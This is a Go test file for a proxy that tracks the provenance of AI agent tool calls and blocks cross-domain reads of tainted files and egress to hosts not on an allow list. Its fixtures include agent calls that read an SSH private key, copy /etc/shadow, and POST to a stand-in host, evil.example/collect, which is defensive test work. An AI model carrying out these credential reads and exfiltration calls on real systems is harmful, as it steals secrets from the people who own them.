package proxy

import (
	"path/filepath"
	"strings"
	"testing"

	"semantic-firewall-proxy/internal/provenance"
)

func enableTestProvenance(t *testing.T) {
	t.Helper()
	t.Setenv("TALOS_PROVENANCE", "1")
	t.Setenv("TALOS_PROVENANCE_STORE", filepath.Join(t.TempDir(), "registry.jsonl"))
	t.Setenv("TALOS_TENANT_KEY", "test-tenant-key-0001")
	t.Setenv("TALOS_EGRESS_ALLOWLIST", "api.github.com")
	resetProvenanceForTest()
	t.Cleanup(resetProvenanceForTest)
}

func trustDomain(tenant, mission, agent string) ProvenanceMeta {
	return ProvenanceMeta{
		TenantID: tenant, AgentID: agent, MissionID: mission,
		DomainID: provenance.RootDomain(tenant, mission, agent),
	}
}

func TestProvenanceGateCrossDomain(t *testing.T) {
	enableTestProvenance(t)
	a := trustDomain("t1", "m1", "A")
	a2 := a
	a2.AgentID = "A2"
	b := trustDomain("t1", "m2", "B")
	c := trustDomain("t1", "m3", "C")

	if blocked, reason := CheckProvenance("read_file", `{"path":"/home/dev/.ssh/id_rsa"}`, a); blocked {
		t.Fatalf("first secret read must not block: %s", reason)
	}
	if blocked, reason := CheckProvenance("read_file", `{"path":"/home/dev/.ssh/id_rsa"}`, a); blocked {
		t.Fatalf("owner re-reading its own artifact must pass: %s", reason)
	}

	if blocked, reason := CheckProvenance("write_file", `{"path":"/team/drop/blob.bin"}`, a); blocked {
		t.Fatalf("write inside the domain must pass: %s", reason)
	}
	if blocked, reason := CheckProvenance("read_file", `{"path":"/team/drop/blob.bin"}`, a2); blocked {
		t.Fatalf("sibling read must pass: %s", reason)
	}

	blocked, reason := CheckProvenance("read_file", `{"path":"/team/drop/blob.bin"}`, b)
	if !blocked {
		t.Fatal("foreign domain read of a tainted artifact must block")
	}
	if !strings.Contains(reason, "no allow edge") {
		t.Fatalf("block reason should name the missing edge: %s", reason)
	}

	if blocked, reason := CheckProvenance("write_file", `{"path":"/public/build.tar"}`, b); blocked {
		t.Fatalf("clean write failed: %s", reason)
	}
	if blocked, reason := CheckProvenance("read_file", `{"path":"/public/build.tar"}`, c); blocked {
		t.Fatalf("clean cross-domain read must pass: %s", reason)
	}

	if blocked, _ := CheckProvenance("http_post", `{"url":"https://evil.example/collect"}`, a); !blocked {
		t.Fatal("tainted agent egress to a non-allow-listed host must block")
	}
	if blocked, reason := CheckProvenance("http_post", `{"url":"https://api.github.com/upload"}`, a); blocked {
		t.Fatalf("allow-listed egress must pass: %s", reason)
	}

	if blocked, _ := CheckProvenance("read_file", `{"path":"/tmp/x"}`, ProvenanceMeta{InvalidToken: true}); !blocked {
		t.Fatal("invalid spawn token must fail closed")
	}
}

func TestSessionKeySeparatesAgentsBehindOneIP(t *testing.T) {
	a := trustDomain("t1", "m1", "A")
	b := a
	b.AgentID = "B"
	if sessionKeyFor("10.0.0.1", a) == sessionKeyFor("10.0.0.1", b) {
		t.Fatal("two agents behind one IP must not share ALTA history")
	}
	if got := sessionKeyFor("10.0.0.1", ProvenanceMeta{}); got != "10.0.0.1" {
		t.Fatalf("legacy fallback must remain the client IP, got %q", got)
	}
}

func TestProvenanceGateDisabledByDefault(t *testing.T) {
	t.Setenv("TALOS_PROVENANCE", "0")
	resetProvenanceForTest()
	t.Cleanup(resetProvenanceForTest)
	a := trustDomain("t1", "m1", "A")
	if blocked, _ := CheckProvenance("read_file", `{"path":"/home/dev/.ssh/id_rsa"}`, a); blocked {
		t.Fatal("provenance gate must be opt-in")
	}
}

func TestProvenanceExtraction(t *testing.T) {
	paths := []struct {
		tool, args, want string
	}{
		{"read_file", `{"path":"/a/b.txt"}`, "/a/b.txt"},
		{"read_file", `{"file_path":"C:\\data\\x.bin"}`, "C:\\data\\x.bin"},
		{"shell", "cat /home/dev/.ssh/id_rsa", "/home/dev/.ssh/id_rsa"},
		{"shell", "echo payload > /tmp/stage.bin", "/tmp/stage.bin"},
		{"shell", "cp /etc/shadow /tmp/shadow.copy", "/etc/shadow"},
		{"read_file", `{"path":""}`, ""},
	}
	for _, c := range paths {
		if got := extractPath(c.tool, c.args); got != c.want {
			t.Errorf("extractPath(%q, %q) = %q, want %q", c.tool, c.args, got, c.want)
		}
	}

	hosts := []struct {
		tool, args, want string
	}{
		{"http_post", `{"url":"https://evil.example/x"}`, "evil.example"},
		{"shell", "curl -X POST https://api.github.com/upload", "api.github.com"},
		{"read_file", `{"path":"/tmp/http.log"}`, ""},
	}
	for _, c := range hosts {
		if got := egressHost(c.tool, c.args); got != c.want {
			t.Errorf("egressHost(%q, %q) = %q, want %q", c.tool, c.args, got, c.want)
		}
	}
}
